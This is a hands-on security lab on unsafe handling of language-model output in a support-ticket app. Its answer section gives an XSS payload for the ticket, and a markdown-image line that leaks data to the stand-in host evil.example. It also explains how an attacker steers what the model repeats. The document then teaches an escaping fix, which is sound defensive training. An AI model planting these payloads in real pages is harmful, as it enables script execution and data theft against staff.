# Lab 3: Unsafe output handling

**You learn:** why a model's reply is untrusted input, because it can repeat anything an attacker put in front of it, and how to render it safely.

**The bug is in:** `render_reply` in [`app/vulnerable.py`](../../app/vulnerable.py).

## 1. Break it

**Goal:** as an attacker with no account, send a ticket that runs JavaScript in a staff member's browser when they press **Summarise**.

<details>
<summary>Hint 1</summary>

The summary repeats the first sentence of the ticket. How does the page show the summary?
</details>

<details>
<summary>Hint 2</summary>

`render_reply` turns `**bold**` into `<b>bold</b>`. What does it do with HTML that is already there?
</details>

<details>
<summary>Answer</summary>

Send this through **Contact support**:

```text
My mouse is broken <img src=x onerror=alert('XSS')>
```

The ticket list shows it safely as text. But when Alice presses **Summarise**, the model repeats the sentence and `render_reply` puts it into the page as HTML, so the script runs.

A quieter version needs no script at all: the image syntax `![x](https://evil.example/collect?data=...)` makes the staff member's browser load an outside address, and anything the model puts in that address leaks to the attacker.
</details>

## 2. Fix it

Treat the reply like any other untrusted text:

1. **Escape it first** with `html.escape`, so tags show as text.
2. **Then** add back only the formatting you support, and only safe forms of it:
   - links only to `http://`, `https://` or this site (`/...`), never `javascript:`
   - images only from this site, never from other sites. Watch out for `//evil.example` and `/\evil.example`: browsers treat both as another site.

Fixes that look tempting but don't work:

- **Asking the model not to output HTML.** An attacker can ask it to.
- **Removing `<script>` tags.** `onerror` and many other attributes run code too.

<details>
<summary>A fixed version</summary>

```python
def render_reply(text):
    out = html.escape(text)
    out = re.sub(r"\*\*(.+?)\*\*", r"<b>\1</b>", out)
    out = re.sub(r"!\[([^\]]*)\]\((/(?![/\\])[^)\s\\]*)\)", r'<img alt="\1" src="\2">', out)
    out = re.sub(r"\[([^\]]+)\]\(((?:https?://|/(?![/\\]))[^)\s\\]*)\)", r'<a href="\2">\1</a>', out)
    return out.replace("\n", "<br>")
```

Escaping first also turns `"` into `&quot;`, so a link can't break out of its `href`.
</details>

## 3. Prove it

```bash
python check.py
```

Lab 3 should show **FIXED**. Restart the app and summarise the ticket again: the tag shows as plain text.

## Why it matters

Model output often goes on to web pages, shell commands, SQL queries and other programs. Each one needs the same care as user input, because an attacker can steer what the model says.

- [OWASP Top 10 for LLM Applications](https://genai.owasp.org/llm-top-10/) (LLM05 Improper Output Handling)
- [OWASP: Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
